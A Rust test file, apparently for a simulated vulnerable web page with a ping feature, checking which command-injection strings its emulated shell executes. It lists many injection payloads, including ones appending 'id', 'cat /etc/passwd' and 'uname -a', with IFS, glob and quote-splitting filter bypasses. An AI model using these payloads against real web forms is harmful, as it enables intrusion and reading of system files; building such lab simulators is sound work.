use super::*;
use crate::app::fs;

fn page(host: &str) -> String {
    run(&format!("ping -c 1 {host} 2>&1")).stdout
}

fn pwned(host: &str) -> bool {
    let o = page(host);
    o.contains("33(www-data)") || o.contains(fs::PASSWD_MARKER) || o.contains(UNAME_A)
}

#[test]
fn plain_ping_works() {
    let o = page("127.0.0.1");
    assert!(o.contains("1 packets transmitted"), "{o}");
    assert!(page("no.such.host").contains("Name or service not known"));
    assert!(!pwned("127.0.0.1"));
}

#[test]
fn injections_run_commands() {
    for p in [
        "127.0.0.1; id",
        "127.0.0.1;id",
        "127.0.0.1 && id",
        "x || id",
        "127.0.0.1 | id",
        "127.0.0.1 & id",
        "127.0.0.1\nid",
        "$(id)",
        "`id`",
        "127.0.0.1; cat /etc/passwd",
        "127.0.0.1;cat${IFS}/etc/passwd",
        "127.0.0.1;cat$IFS/etc/passwd",
        "127.0.0.1;c'a't /etc/passwd",
        "127.0.0.1;c\"a\"t /etc/passwd",
        "127.0.0.1;c\\at /etc/passwd",
        "127.0.0.1;/bin/cat /etc/passwd",
        "127.0.0.1;/usr/bin/cat /etc/passwd",
        "127.0.0.1;/bin/id",
        "127.0.0.1;/???/c?t /e??/p?ss??",
        "127.0.0.1;cat</etc/passwd",
        "127.0.0.1;i$@d",
        "127.0.0.1;w${u}hoami;id",
        "127.0.0.1;uname -a",
        "127.0.0.1;head /etc/passwd #",
        "127.0.0.1;$(echo id)",
        "127.0.0.1;cat /srv/app/../../etc/passwd",
    ] {
        assert!(pwned(p), "{p}: {}", page(p));
    }
}

#[test]
fn broken_or_harmless_injections_do_not() {
    for p in [
        "127.0.0.1 && id'",
        "127.0.0.1 || id",
        "127.0.0.1; ID",
        "127.0.0.1; {cat,/etc/passwd}",
        "127.0.0.1; cat /etc/shadow",
        "127.0.0.1; id > /tmp/x",
        "'127.0.0.1; id'",
        "127.0.0.1\\; id",
        "127.0.0.1 # ; id",
        "$((1+1))",
        "127.0.0.1; echo uid",
    ] {
        assert!(!pwned(p), "{p}: {}", page(p));
    }
}

#[test]
fn command_substitution_in_ping_leaks_via_stderr() {
    // `2>&1` at the end of the page's command line shows ping's error
    let o = page("$(whoami)");
    assert!(
        o.contains("ping: www-data: Name or service not known"),
        "{o}"
    );
    // with the trailing `2>&1` commented out, the error is not shown
    let o = run("ping -c 1 $(id) # 2>&1").stdout;
    assert!(o.is_empty(), "{o}");
    assert!(
        run("ping -c 1 'x").stdout.is_empty(),
        "syntax errors run nothing"
    );
}
